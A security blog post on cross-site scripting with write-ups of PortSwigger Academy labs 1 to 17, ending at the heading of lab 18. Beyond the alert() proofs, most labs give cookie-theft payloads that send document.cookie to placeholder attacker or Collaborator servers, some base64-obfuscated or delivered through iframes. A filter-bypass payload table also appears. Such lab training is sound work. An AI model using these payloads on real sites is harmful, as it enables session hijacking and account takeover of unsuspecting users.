---
title: "Cross-Site Scripting (XSS)"
date: 2026-10-26
draft: false
aliases:
  - /posts/xss/
description: "Theory, testing methodology, bypass techniques and PortSwigger XSS lab write-ups."
tags:
  - xss
  - web
  - owasp
  - labs
categories:
  - methodology
---

## Description 

Cross-Site Scripting (XSS) is a vulnerability defined under [CWE-79](https://cwe.mitre.org/data/definitions/79.html) - *Improper Neutralization of Input During Web Page Generation* - and it sits in the Injection category (A03) of the [OWASP Top Ten 2025](https://owasp.org/Top10/2025/). It occurs when an application includes attacker-controllable data in a web page without properly validating or encoding it. The browser then treats that data as code (usually JavaScript) instead of text, so the injected script executes whenever the page is viewed.

Because the script runs inside the victim's browser with the privileges of the vulnerable origin, it can read anything the victim can read on that page - cookies, tokens, page content - and perform actions on the victim's behalf. Note from PortSwigger: a proof of concept with `alert()` is used simply to prove arbitrary JavaScript execution on a given domain - `alert(document.domain)` or `alert(window.origin)` makes it explicit which origin the script is executing in.

## Impact 

- **Session hijacking** - stealing the victim's session cookie and impersonating them.
- **Account takeover** - performing actions as the victim; stored XSS in an admin panel is the classic path.
- **Credential theft** - injecting a fake login form or a keylogger to capture what the user types.
- **Defacement** - changing the page content, title or background image.
- **Data exfiltration** - reading sensitive data rendered on the page and sending it to an attacker-controlled server (Collaborator / exploit server).
- **CSRF bypass** - XSS can defeat CSRF protections because the request is made from within the trusted origin and the token can be read directly from the response.

## Types of XSS 

| Type | Explanation |
| :-- | :-- |
| **Stored (Persistent) XSS** | The payload is stored by the server (database, comments, logs) and executed for every user who views the affected page. |
| **Reflected (Non-Persistent) XSS** | The payload is returned in the response of the same request (search results, error messages) and must be delivered to the victim (via a link, email or exploit server). |
| **DOM-based XSS** | A non-persistent type where the payload executes entirely in the browser - the source (such as `location.hash`) is written directly into the DOM, so the data never needs to reach the server. |
| **Blind XSS** | A form of stored XSS where the payload is stored and triggered in a location you cannot see (an admin panel, a log viewer, a support ticket). It is detected with an out-of-band payload (XSS Hunter, Collaborator, or an `img`/`script src` pointing at your own server). |

## Where to Look For 

- **Search boxes** and result pages - reflected XSS in the search term.
- **Comment / review / profile fields** - any input that is displayed back to other users (stored XSS).
- **Error messages** and form-validation feedback.
- **URL parameters and path segments** that are reflected in the page - `?search=`, `?id=`, `?storeId=`, `?returnPath=`, `?randome=`.
- **HTTP headers** reflected in the response - `User-Agent`, `Referer`, `Host`.
- **Input that lands inside an HTML attribute** - `value="..."`, `href="..."`, `onclick="..."`.
- **JavaScript contexts** - inside a string literal, a template literal, or a `document.write` call.

## Sources and Sinks 

To understand DOM-based XSS, we need to understand the concept of **source** and **sink**:

- **Source** - the JavaScript object that holds attacker-controlled input.
- **Sink** - the function that writes that input to the DOM (or executes it) in a dangerous way.

A page is vulnerable to DOM XSS when data propagates from a source to a sink without sanitization. The most common source is the URL, accessed through the `window.location` object.

| Sources | Sinks |
| :-- | :-- |
| `location.search` | `document.write()` / `document.writeln()` / `document.domain` |
| `location.hash` | `element.innerHTML` / `element.outerHTML` / `element.insertAdjacentHTML` |
| `location.href` / `document.URL` | `eval()` (JavaScript execution sink) |
| `document.referrer` | jQuery sinks: `$()` selector, `.attr()`, `.add()`, `.after()`, `.append()` |
| `window.name` | `location`, `location.href`, `location.assign()` (navigation sinks) |
| `postMessage` event data | `element.src`, `form.action` (attribute sinks) |
| `document.cookie` (as data to steal, through a fetch/location) | `setTimeout()` / `setInterval()` with a string argument |

## How to Analyze JavaScript Codes 

1. Open the page source (`Ctrl+U`) or DevTools **Sources** and look for inline `<script>` blocks and loaded files.
2. Search every script for sinks: `write`, `innerHTML`, `eval`, `$(` , `attr(`.
3. For each sink, trace the value backwards to its source (`location.search`, `location.hash`, `document.URL`). DevTools `Ctrl+Shift+F` searches all loaded JavaScript.
4. Check whether the value is validated, sanitized or escaped along the way - and for *which* characters.
5. Determine the context the value lands in (between HTML tags, inside an attribute, inside a JavaScript string, inside a template literal) and choose the payload for that context.
6. Confirm in the browser console, for example `decodeURIComponent(window.location.hash.slice(1))` prints exactly what the script will pass to the sink.
7. Burp Suite's **DOM Invader** extension automates most of this: it traces sources to sinks and highlights the injection point.

## Bypass Techniques 

Based off [HackTricks](https://hacktricks.wiki/pentesting-web/xss-cross-site-scripting/index.html) and [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection).

| Technique | Example | When to use |
| :-- | :-- | :-- |
| **Between HTML tags** | `<script>alert(1)</script>` | Input is rendered as text between tags, nothing encoded |
| **Event handlers** | `<img src=1 onerror=alert(1)>` | `<script>` is blocked, or the sink is `innerHTML` |
| **SVG animation event** | `<svg><animate onbegin=alert(1) attributeName=x>` | Only SVG markup is allowed |
| **Body / media events** | `<body onload=alert(1)>`, `<audio autoplay onplay=alert(1)>` | Only those specific tags are allowed |
| **Attribute break-out** | `" autofocus onfocus=alert(1) x="` | Input is inside an attribute value and angle brackets are encoded |
| **`javascript:` URI** | `javascript:alert(1)` | Input lands inside `href` / `src` attributes |
| **AngularJS expression** | `{{$on.constructor('alert(1)')()}}` | `ng-app` is present (client-side template injection) |
| **HTML-entity bypass** | `&apos;-alert(1)-&apos;` | Quotes are escaped inside an `onclick` attribute - the browser decodes entities before JS parsing |
| **Break out of a JS string** | `'-alert(1)-'` or `';alert(1);//` | Input is inside a single-quoted JavaScript string |
| **Backslash neutralization** | `\';alert(1);//` | The application escapes `'` with `\` but does not escape `\` itself |
| **Close the existing script** | `</script><script>alert(1)</script>` | Input is inside the script tag but not inside a string |
| **Template literal** | `${alert(1)}` | Input is inside a backtick template literal - no break-out needed |
| **WAF obfuscation** | `<ScRiPt>`, `<img/src=1/onerror=alert(1)>`, mixed case, `/` separators | Naive filters that match exact tag/event strings |
| **Mutation / double payload** | `<><img src=1 onerror=alert(1)>` | The filter replaces only the *first* `<`/`>` it finds |
| **Encoding** | `%3Cscript%3E`, `\u003c`, `String.fromCharCode()`, entities | Filters that block literal characters but not their encoded forms |

## Tools Usage 

- **Burp Suite Professional** - Scanner (finds most reflected and stored XSS automatically), **Collaborator** (out-of-band detection and cookie exfiltration), and **DOM Invader** (built-in tool that traces sources to sinks and flags DOM XSS).
- **Browser DevTools** (Chrome/Firefox) - *Elements* and *Console* to inspect the live DOM and test expressions, *Sources* to read the page scripts, `Ctrl+Shift+F` to search all loaded JavaScript.
- **Dalfox** - fast, actively maintained automated XSS scanner with parameter analysis.
- **XSStrike** - automated detection with built-in WAF bypass.
- **XSS Hunter Express** (self-hosted, or https://xsshunter.trufflesecurity.com) - blind XSS detection: host a payload and get a callback with the page contents, cookies and DOM when it fires.
- **OWASP ZAP** - active/passive scanning with an XSS alerting framework.
- **Hackvertor** (Burp extension) - encode/decode payloads quickly when testing encoding-based bypasses.

## PortSwigger XSS Labs 

### Lab 1 : Reflected XSS into HTML context with nothing encoded

**Goal :** Perform a cross-site scripting attack that calls the alert function.

**Analysis :** The lab says there is a reflected XSS vulnerability in the search functionality. When we input a `<` character, we can see in the output that it is not encoded, so we can assume this is vulnerable.

**Exploitation :** Put the below payload in the search function.

Payload - `<script>alert(window.origin)</script>`

![Lab 1 - payload reflected in the search results page](/images/XSS/Lab1.png)

### Lab 2 : Stored XSS into HTML context with nothing encoded

**Goal :** Submit a comment that calls the alert function when the blog post is viewed.

**Analysis :** The lab says there is a stored XSS vulnerability in the comment functionality.

**Exploitation :** Put the below payload in the comment field.

Payload - `<script>alert(window.origin)</script>`

![Lab 2 - payload fired when the blog post is viewed](/images/XSS/Lab2.png)

### Lab 3 : DOM XSS in document.write sink using source location.search

**Goal :** Perform a cross-site scripting attack that calls the alert function.

**Analysis :** When we input `12345` and search, we can see our input comes back inside

`<img src="/resources/images/tracker.gif?searchTerms=12345">` and when we view the page source there is

```javascript
function trackSearch(query) {
                        document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
                    }
                    var query = (new URLSearchParams(window.location.search)).get('search');
                    if(query) {
                        trackSearch(query);
                    }
```

How the script works: the **source** is `location.search` - `new URLSearchParams(window.location.search)` reads the query string and `.get('search')` takes the `search` parameter into `query`. The **sink** is `document.write()`, which writes the value into the page while the document is still being parsed. Because `query` is concatenated straight into the `<img src="...">` string, our input lands inside the double-quoted `src` attribute. The browser HTML-parses this, so a `"` inside our input ends the attribute and a `>` ends the tag - whatever comes after that becomes new markup:

```html
<img src="/resources/images/tracker.gif?searchTerms=12345">
```

It renders like above, so the attacker can try to break out of the attribute and the tag and place a malicious payload.

**Exploitation :** If we use a normal payload such as `<script>alert(window.origin)</script>`, the result will be like below:

```html
<img src="/resources/images/tracker.gif?searchTerms=<script>alert(window.origin)</script>">
```

The payload is just text inside the attribute - it never executes. We need to break out of the double quote `"` and the `<img>` tag, so all we have to do is put `">` at the start:

```html
"><script>alert(window.origin)</script>
```

Result - the rendered output becomes:

```html
<img src="/resources/images/tracker.gif?searchTerms=""><script>alert(window.origin)</script>
```

The `"` closes the attribute value, the `>` closes the tag, and the `<script>` is now real markup that executes.

And the lab is solved.

![Lab 3 - the payload broke out of the img tag and executed](/images/XSS/Lab3.png)

### Lab 4 : DOM XSS in innerHTML sink using source location.search

**Goal :** Perform a cross-site scripting attack that calls the alert function.

**Analysis :** We can perform the analysis like the previous lab and find our input `123456`:

```html
<span id="searchMessage">123456</span>
```

inside a span element, so we will look at the JavaScript code to understand the query:

```javascript
<script>
  function doSearchQuery(query) {
  document.getElementById('searchMessage').innerHTML = query;
  }
   var query = (new URLSearchParams(window.location.search)).get('search');
   if(query) {
    doSearchQuery(query);
      }
</script>
```

How the script works: the **source** is again `location.search` (`.get('search')`), and the **sink** is `innerHTML` - it sets the HTML content of the element with id `searchMessage` to our raw input. `innerHTML` parses the string as HTML, so any markup we inject is parsed and rendered inside the span. One important property: markup inserted via `innerHTML` is parsed as HTML and never executed as script - a `<script>` tag inserted this way does **not** run (and `svg onload` events do not fire either). So the payload must use an HTML element with an event handler such as `onerror`, not a script tag.

**Exploitation :** Break out of the span element by inserting an HTML element:

```html
<span id="searchMessage"><img src=1 onerror=alert(window.origin)></span>
```

Payload - `<img src=1 onerror=alert(window.origin)>`

![Lab 4 - img onerror payload executed via innerHTML](/images/XSS/Lab4.png)

And the lab is solved.

### Lab 5 : DOM XSS in jQuery anchor href attribute sink using location.search source

**Goal :** Make the "back" link alert document.cookie.

**Analysis :** When we submit the form and search for our input like in the previous labs, we can't see anything in the page, so we view the page source and analyze the JavaScript code:

```javascript
$(function() {
$('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
});
```

How the script works: the **source** is the `returnPath` parameter of `location.search`, and the **sink** is jQuery's `.attr()` call, which writes that value directly into the `href` attribute of the `#backLink` element. Because the `href` value is fully attacker-controlled, we can make the link point to a `javascript:` URI. The browser executes a `javascript:` URI as script in the origin of the page when the link is clicked.

```html
 <a href="/feedback?returnPath=/feedback">Submit feedback</a>
```

The return path is what the back link points to - here it goes back to the feedback form.

**Exploitation :**

Payload - `javascript:alert(document.cookie)`

When we put this payload, and the user clicks the back button, the alert will pop up and the user's cookie will be shown.

![Lab 5 - clicking the back link executes the javascript: URI](/images/XSS/Lab5.png)

### Lab 6 : DOM XSS in jQuery selector sink using a hashchange event

**Goal :** Deliver an exploit to the victim that calls the print() function in their browser.

**Analysis :** When we analyze the lab, we can see there is a `#` (hash) sign that can be put after the URL, which gets concatenated with the post name as shown below:

`https://0a0800dc0462ca3b80e70305001900f5.web-security-academy.net/#Protect%20Your%20Smart%20Home%20Gadgets%20From%20Cyber%20Attacks`

We also look for the JavaScript code:

```javascript
$(window).on('hashchange', function(){
  var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
  if (post) post.get(0).scrollIntoView();
  });
```

How the script works: the **source** is `window.location.hash` - everything after `#`, starting at index 1 so the `#` itself is skipped (`slice(1)`), then `decodeURIComponent` decodes it. The value is concatenated into a jQuery selector string: `section.blog-list h2:contains(<input>)`, which is passed to the jQuery factory function `$()`. Two things make this exploitable: (1) the hash part of the URL is fully user-controlled, and (2) when `$()` is given a string that starts with `<`, jQuery creates DOM elements from it as HTML instead of selecting an element. So our input can close the `:contains(` part and the `)` argument, then open a new tag with an event handler. The `hashchange` event only fires when the hash changes *after* the page has loaded - which is why delivery needs the iframe trick below.

When we put `decodeURIComponent(window.location.hash.slice(1))` in the console, we can see the post behind the hash sign `#` will be shown.

![Lab 6 - the hash value decoded in the browser console](/images/XSS/Lab6-1.png)

**Exploitation :** This can lead to a vulnerability because the part behind the `#` sign is controlled by the user.

If we put something like `<img src="1" onerror=print(window.origin)>` behind the hash sign, we can see the vulnerability works.

But if we send this URL to the victim, it will not work, because the page must already be loaded for the hash to change.

So we will use an `<iframe></iframe>` to send the payload to the victim: the iframe loads the lab URL, and on load it appends the payload to the URL - that changes the hash and fires the `hashchange` event.

Payload - `<iframe src="lab_url" onload="this.src+='<img src=1 onerror=print(window.origin)>'"></iframe>`

Cookie Stealing Payloads For Exam -

```javascript
fetch(`https://YOUR-EXPLOIT-SERVER/?c=${window["document"]["cookie"]}`)
```

Base64 encode the above, put that inside `eval(atob(...))` under the payload, and send it to the victim.

```html
<iframe src="https://TARGET-LAB-URL" 
  onload="this.src+='<img src=1 onerror=eval(atob('base64'))>'"></iframe>
```

Simpler One -

```html
<iframe src="https://TARGET.net/#" onload="document.location='http://OASTIFY.COM/?cookies='+document.cookie">
</iframe>
```

***Note: if the cookie is secured with the HttpOnly flag enabled, the cookie cannot be stolen using XSS.***

### Lab 7 : Reflected XSS into attribute with angle brackets HTML-encoded

**Goal :** Perform a cross-site scripting attack that injects an attribute and calls the alert function.

**Analysis :** When we perform the analysis with Burp, we can see that `<` is encoded in the value tag. So we try to bypass the value tag and check whether the payload works.

**Exploitation :**

`value="what-we-put-here">` - so we try to break out with `"onmouseover="alert(window.origin)"`.

Payload - `"onmouseover="alert(window.origin)"`

![Lab 7 - breaking out of the value attribute with an event handler](/images/XSS/Lab7.png)

Cookie Stealing Payload -

`" autofocus onfocus="fetch('https://YOUR-EXPLOIT-SERVER/?c='+document.cookie)" x="`

`" autofocus onfocus="document.location='https://YOUR-EXPLOIT-SERVER/?c='+document.cookie" x="`

### Lab 8 : Stored XSS into anchor href attribute with double quotes HTML-encoded

**Goal :** Submit a comment that calls the alert function when the comment author's name is clicked.

**Analysis :** When we analyze the lab by inputting `<"`, we can see in the website page there is `href="<"">`, where `<` is not encoded but `"` is encoded - so there is some kind of encoding rules that the lab applies.

Because the `"` is encoded, we cannot break out of the attribute, but the value is still written raw into the `href` attribute of the author-name link. That makes the `javascript:` pseudo-protocol the way in: the browser executes a `javascript:` URI as script when the user clicks the link.

**Exploitation :** We break out of the href tag by using `javascript:alert(window.origin)`; when the user clicks his profile page, the alert will pop up.

Payload - `javascript:alert(window.origin)`

Cookie Stealing Payloads :

```javascript
javascript:fetch(`https://YOUR-EXPLOIT-SERVER/?c=${window["document"]["cookie"]}`)
```

```javascript
javascript:document.location='https://YOUR-EXPLOIT-SERVER/?c='+document.cookie
```

We can also use `eval(atob(...))` for WAF bypass.

![Lab 8 - the javascript: URI fires when the author name is clicked](/images/XSS/Lab8.png)

### Lab 9 : Reflected XSS into a JavaScript string with angle brackets HTML encoded

**Goal :** Perform a cross-site scripting attack that breaks out of the JavaScript string and calls the alert function.

**Analysis :** When we analyze the JavaScript, we can see our input goes through

`var searchTerms = '<script>alert(1)</script>';`

into the variable `searchTerms`, which encodes the `<` and `>` tags but does not encode the single quote `'`.

The encoding of `<` and `>` stops us from introducing new HTML tags, but our input is still inside a single-quoted JavaScript string literal, and the quote is untouched - so we can close the string and write our own JavaScript.

**Exploitation :** We will break out of the encoded tags by using the payload below - the `'` closes the string literal, the `;` ends the statement, `alert(1)` is our injected code, and `//` comments out the rest of the original line so nothing breaks:

Payload - `';alert(1);//`

Cookie Stealing Payloads - `';fetch('https://YOUR-EXPLOIT-SERVER/?c='+document.cookie);//`

![Lab 9 - breaking out of the JavaScript string](/images/XSS/Lab9.png)

### Lab 10 : DOM XSS in document.write sink using source location.search inside a select element

**Goal :** Perform a cross-site scripting attack that breaks out of the select element and calls the alert function.

**Analysis :** When we analyze the JavaScript code of the lab:

```javascript
<script>
var stores = ["London","Paris","Milan"];
var store = (new URLSearchParams(window.location.search)).get('storeId');
document.write('<select name="storeId">');
if(store) {
document.write('<option selected>'+store+'</option>');
}
for(var i=0;i<stores.length;i++) {
if(stores[i] === store) {
continue;
}
document.write('<option>'+stores[i]+'</option>');
}
document.write('</select>');
</script>
```

How the code works: it builds a `<select>` dropdown dynamically. The **source** is `storeId` from `location.search` and the **sink** is `document.write()` - the value is written raw inside the `<option selected>` tags with no HTML encoding. Anything we put in the `storeId` parameter becomes part of the page while the document is still being parsed, so we can close the `<option>` and `<select>` tags and inject our own markup.

Whatever we put in the `storeId` parameter will show up as a new item in the select list:

```html
<select name=storeID>
<option selected>input</option>
```

So we need to break out of the `select` tag.

![Lab 10 - our input reflected inside the select element](/images/XSS/Lab10-1.png)

**Exploitation :**

Payloads - `gadak</select><img src=1 onerror=alert(window.origin)>`

![Lab 10 - breaking out of the select element](/images/XSS/Lab10-2.png)

Cookie stealing payloads -

`"></select><script>document.location='https://YOUR-EXPLOIT-SERVER/?c='+document.cookie</script>`

### Lab 11 : DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded

**Goal :** Perform a cross-site scripting attack that executes an AngularJS expression and calls the alert function.

**Analysis :** When we analyze the page, we can see the application uses AngularJS, which can be seen with `ng-app` on inspect. When a site uses the `ng-app` attribute, AngularJS processes the page and evaluates anything inside `{{ }}` as an AngularJS expression - so if user input lands inside those curly braces, it becomes client-side template injection.

**Exploitation :**

Payload - `{{$on.constructor('alert(window.origin)')()}}`

How this payload works: AngularJS expressions have access to scope objects, and every scope inherits from the `$on` object, which exposes Angular's event methods. `$on.constructor` is therefore the `Function` constructor. Calling `Function('alert(window.origin)')` compiles the string as a function body, and the trailing `()` invokes it - so arbitrary JavaScript runs without ever using angle brackets or an event handler.

![Lab 11 - the AngularJS expression executed](/images/XSS/Lab11.png)

Cookie Stealing Payloads -

```javascript
{{$on.constructor('document.location="https://YOUR-EXPLOIT-SERVER/?c="+document.cookie')()}}

```

```javascript
{{$on.constructor('fetch("https://YOUR-EXPLOIT-SERVER/?c="+document.cookie)')()}}

```

### Lab 12 : Reflected DOM XSS

**Goal :** Create an injection that calls the alert() function.

**Analysis :** When we analyze the lab's JavaScript, we can see there is a use of the `eval` function which is very dangerous:

```javascript
function search(path) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };
    xhr.open("GET", path + window.location.search);
    xhr.send();
```

How the script works: it fetches a JSON search-results file, concatenates the response text into a string of JavaScript source (`'var searchResultsObj = ' + responseText`), and passes it to `eval()`, which executes that string as code. Our search term comes back inside that JSON, so if we can break out of the JSON string context we get raw JavaScript execution. The application escapes `"` as `\"` (and restricts `{`), so a plain quote break-out is neutralized by the added backslash.

![Lab 12 - the app escapes double quotes with a backslash](/images/XSS/Lab12-1.png)

Payload - `asd\"};alert(window.origin);//`

![Lab 12 - the payload executed](/images/XSS/Lab12-1.png)

How this payload works: we include our own backslash before the quote. The application's escaping turns our `"` into `\"`, so the browser ends up seeing `\\"` in the JavaScript source - the first backslash escapes the second one (so it stays a literal backslash inside the string), and the `"` then terminates the string. The `}` closes the `searchResultsObj` object we were inside, `alert(window.origin)` runs as real JavaScript, and `//` comments out the leftover text so the rest of the line does not cause a syntax error.

Cookie Stealing payloads -

```text
fetch('https://YOUR-EXPLOIT-SERVER/?c='+btoa(document.cookie))
```

Base64 encode the above:

```text
\"-eval(atob('BASE64_STRING_HERE'))}//
```

*Note: the same `\"` break-out structure appears in BSCP exam-prep repos as `\"-fetch('http://burp.oastify.com?c='+btoa(document.cookie))}//` - supplying our own backslash first is the core of the trick.*

### Lab 13 : Stored DOM XSS

**Goal :** Exploit this vulnerability to call the alert() function.

**Analysis :** The lab uses the escapeHTML function to protect against the potential XSS vulnerability:

```javascript
function loadComments(postCommentPath) {
    let xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            let comments = JSON.parse(this.responseText);
            displayComments(comments);
        }
    };
    xhr.open("GET", postCommentPath + window.location.search);
    xhr.send();

    function escapeHTML(html) {
        return html.replace('<', '&lt;').replace('>', '&gt;');
    }

    function displayComments(comments) {
        let userComments = document.getElementById("user-comments");

        for (let i = 0; i < comments.length; ++i)
        {
            comment = comments[i];
            let commentSection = document.createElement("section");
            commentSection.setAttribute("class", "comment");

            let firstPElement = document.createElement("p");

            let avatarImgElement = document.createElement("img");
            avatarImgElement.setAttribute("class", "avatar");
            avatarImgElement.setAttribute("src", comment.avatar ? escapeHTML(comment.avatar) : "/resources/images/avatarDefault.svg");

            if (comment.author) {
                if (comment.website) {
                    let websiteElement = document.createElement("a");
                    websiteElement.setAttribute("id", "author");
                    websiteElement.setAttribute("href", comment.website);
                    firstPElement.appendChild(websiteElement)
                }

                let newInnerHtml = firstPElement.innerHTML + escapeHTML(comment.author)
                firstPElement.innerHTML = newInnerHtml
            }

            if (comment.date) {
                let dateObj = new Date(comment.date)
                let month = '' + (dateObj.getMonth() + 1);
                let day = '' + dateObj.getDate();
                let year = dateObj.getFullYear();

                if (month.length < 2)
                    month = '0' + month;
                if (day.length < 2)
                    day = '0' + day;

                dateStr = [day, month, year].join('-');

                let newInnerHtml = firstPElement.innerHTML + " | " + dateStr
                firstPElement.innerHTML = newInnerHtml
            }

            firstPElement.appendChild(avatarImgElement);

            commentSection.appendChild(firstPElement);

            if (comment.body) {
                let commentBodyPElement = document.createElement("p");
                commentBodyPElement.innerHTML = escapeHTML(comment.body);

                commentSection.appendChild(commentBodyPElement);
            }
            commentSection.appendChild(document.createElement("p"));

            userComments.appendChild(commentSection);
        }
    }
};
```

How escapeHTML works: it only neutralizes the two characters that would start an HTML tag - it replaces the **first** `<` it finds with `&lt;` and the **first** `>` with `&gt;`. `String.replace()` with a string pattern replaces only the first match, so only the first `<` and the first `>` in any comment are encoded; everything after them stays raw.

So we test with `<><test>` to see whether the encoding really works for all characters:

```html
"&lt;&gt;<test>"
```

We can see it only works for the first ones - `"&lt;&gt;<test>"`.

![Lab 13 - only the first angle brackets were encoded](/images/XSS/Lab13-1.png)

**Exploitation :**

Payload - `<><img src=1 onerror=alert(window.origin)>`

The first `<` and `>` are the ones that get encoded (`&lt;` and `&gt;`), so they are harmless; the raw `<img>` tag that comes after them is inserted into the page and its `onerror` handler executes.

When we put this payload above, we can see it works.

![Lab 13 - the raw img tag executed after the encoded pair](/images/XSS/Lab13-2.png)

### Lab 14 : Reflected XSS into HTML context with most tags and attributes blocked

**Goal :** Perform a cross-site scripting attack that bypasses the WAF and calls the print() function.

**Analysis :** When we put some kinds of payloads like `<script>alert(window.origin)</script>`, we can see there is "Tag is not allowed". We also need to bypass for the event handler.

**Exploitation :** Try to enumerate the tags and events using Burp Intruder plus the cheat sheet: https://portswigger.net/web-security/cross-site-scripting/cheat-sheet

Click "copy tags to clipboard" → use simple lists → paste the payload lists → attack → find 200.

![Lab 14 - enumerating allowed tags with Intruder](/images/XSS/Lab14-1.jpg)

![Lab 14 - enumerating allowed events with Intruder](/images/XSS/Lab14-2.jpg)

We can see the `body` tag and `onresize` event are allowed. Based on that, we will craft an exploit that doesn't need user interaction.

Payload - `<iframe src="lab_url" onload=this.style.width='100px'></iframe>`

```html
<iframe src="https://0a65000a04fe111b83ad87b800e80014.web-security-academy.net/?search=%22%3E%3Cbody+onresize%3Dprint()%3E" onload=this.style.width='100px'></iframe>
```

How this works: the reflected payload `"><body onresize=print()>` closes the search term attribute and the surrounding tag, then opens a `<body>` element whose `onresize` fires whenever the page is resized. The exploit is delivered inside an iframe pointed at that URL: the iframe's own `onload` handler sets its width to `100px`, which resizes the inner page - the resize triggers the body's `onresize` with no user interaction at all.

Cookie Stealing Payloads -

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search=<body onresize=fetch('https://COLLAB/?c='+document.cookie)>" onload=this.style.width='100px'></iframe>
```

URL-encoded version -

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=fetch('https://YOUR-COLLABORATOR.oastify.com/?c='%2Bdocument.cookie)%3E" onload=this.style.width='100px'></iframe>
```

### Lab 15 : Reflected XSS into HTML context with all tags blocked except custom ones

**Goal :** Perform a cross-site scripting attack that injects a custom tag and automatically alerts document.cookie.

**Analysis :** This lab is the same as the one above, which blocks most of the tags, so all you need to do is:

Try to enumerate the tags and events using Burp Intruder plus the cheat sheet: https://portswigger.net/web-security/cross-site-scripting/cheat-sheet

Click "copy tags to clipboard" → use simple lists → paste the payload lists → attack → find 200.

In this lab, the other tags also got 200, but we will only use the custom tag because the lab says that is the only one that works.

***Note: if the `xss` tag is contained in the 200-response tags, we can consider this as custom tag usage.***

**Exploitation :**

Payload -

```html
<xss onfocus=console.log("hello") autofocus tabindex=1>
```

we use this to confirm the console output → "hello"

![Lab 15 - console.log confirmation on the custom tag](/images/XSS/Lab15-1.jpg)

```html
<script>
location="https://0a8f00990417b49f809a213900fe0079.web-security-academy.net/?search=<xss+onfocus%3dalert(document.cookie)+autofocus+tabindex%3d1>"
</script>
```

![Lab 15 - the location redirect delivering the custom-tag payload](/images/XSS/Lab15-2.jpg)

Cookie Stealing Payloads -

```text
fetch() (Modern & Clean)    <xss id=x onfocus=fetch('https://COLLAB/?c='+document.cookie) tabindex=1>#x
```

```text
location (Most Reliable)    <xss id=x onfocus=document.location='https://COLLAB/?c='+document.cookie tabindex=1>#x
```

```html
<script>
    location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dfetch(%27https://YOUR-COLLABORATOR.oastify.com/?c=%27%2Bdocument.cookie)+tabindex%3D1%3E#x';
</script>
```

Use `<script>location="...">` (or `window.location`) when the payload relies on user interaction or focus (like `onfocus`, `onmouseover`, `#x` fragments, or `autofocus`).

These payloads are correct and ready for BSCP exam preparation: the `<xss onfocus=alert(1) autofocus tabindex=1>` vector is taken straight from the "onfocus (autofocus)" section of the PortSwigger XSS cheat sheet, and the `id=x ... #x` variant is the cheat sheet's `onfocus` vector. The same break-out appears in the BSCP exam-prep repos as `<xss id=x onfocus=document.location="http://burp.oastify.com/?c="+document.cookie tabindex=1>#x`.

### Lab 16 : Reflected XSS with some SVG markup allowed

**Goal :** Perform a cross-site scripting attack that calls the alert() function.

**Analysis :** This lab is also the same as the previous labs, which block the tags, and we need to bypass with the previous methodology.

Try to enumerate the tags and events using Burp Intruder plus the cheat sheet: https://portswigger.net/web-security/cross-site-scripting/cheat-sheet

Click "copy tags to clipboard" → use simple lists → paste the payload lists → attack → find 200.

**Exploitation :**

Payload -

```html
<svg><animatetransform onbegin=console.log(window.origin) attributeName=transform>
```

```html
<svg><animatetransform+onbegin%3dalert(window.origin)+attributeName%3dtransform>
```

How this works: the `onbegin` event fires when the SVG animation begins, so it executes without any user interaction. `window.origin` returns the origin (scheme, host and port) of the page the script is running in - for example `https://0a65000a04fe111b83ad87b800e80014.web-security-academy.net`. Logging it in the browser console proves where the injected code executed; in the lab we replace `console.log(window.origin)` with `alert(window.origin)` to trigger the pop-up.

Cookie Stealing Payloads -

Original payload without encoding:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search="><svg><animatetransform onbegin=document.location='https://YOUR-COLLABORATOR.oastify.com/?cookies='+document.cookie;>"></iframe>
```

URL-encoded version:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search=%22%3E%3Csvg%3E%3Canimatetransform%20onbegin%3Ddocument.location%3D%27https%3A%2F%2FYOUR-COLLABORATOR.oastify.com%2F%3Fcookies%3D%27%2Bdocument.cookie%3B%3E">
</iframe>
```

### Lab 17 : Reflected XSS in canonical link tag

**Goal :** Perform a cross-site scripting attack on the home page that injects an attribute that calls the alert function.

**Analysis :** When we set a new parameter with any value, we can see that the input reaches the canonical tag:

```html
<link rel="canonical" href='https://0a2700660401b81385672648004f00dc.web-security-academy.net/?randome=test'
```

![Lab 17 - our input reflected inside the canonical href](/images/XSS/Lab17-1.jpg)

How we bypass it: the `link` element is normally not focusable and does not fire click events, but `accesskey` gives us exactly the user interaction the lab requires. Single quotes `'` are not encoded, so we can break out of the `href` attribute and add our own attributes: `onclick='alert(window.origin)'` supplies the code, and `accesskey='x'` binds it to a keyboard shortcut. In Chrome, pressing Alt+Shift+X (Ctrl+Alt+X on macOS) focuses the link and fires the `onclick` event. The user has to load our page and press that shortcut - that is the user interaction the lab asks for. `%09` is a URL-encoded tab, used as an attribute separator because raw spaces would end the URL parameter.

**Exploitation :** we use `%09` (tab) for spaces and, for the user interaction the lab provides, we use the `accesskey=''` function.

Payload -

```text
/?randome=test'%09onclick='alert(window.origin)'%09accesskey='x'
```

Cookie Stealing Payloads -

```text
/?randome=test'%09onclick='document.location="https://YOUR-EXPLOIT-SERVER/?c="+document.cookie'%09accesskey='x'
```

```text
/?randome=test'%09onclick='fetch("https://YOUR-EXPLOIT-SERVER/?c="+document.cookie)'%09accesskey='x'
```

*Exam approach: because this payload only fires on user interaction, deliver the lab URL to the victim and instruct them (through the delivered page) to press Alt+Shift+X. If an event that fires without interaction is allowed, prefer that instead. The BSCP exam-prep repos use the compressed form `'accesskey='x'onclick='alert(1)` for the same idea.*

### Lab 18 : Reflected XSS into a JavaScript string with single quote and backslash escaped

**Goal :** Perform a cross-site scripting attack that breaks out of the JavaScript string and calls the alert function.

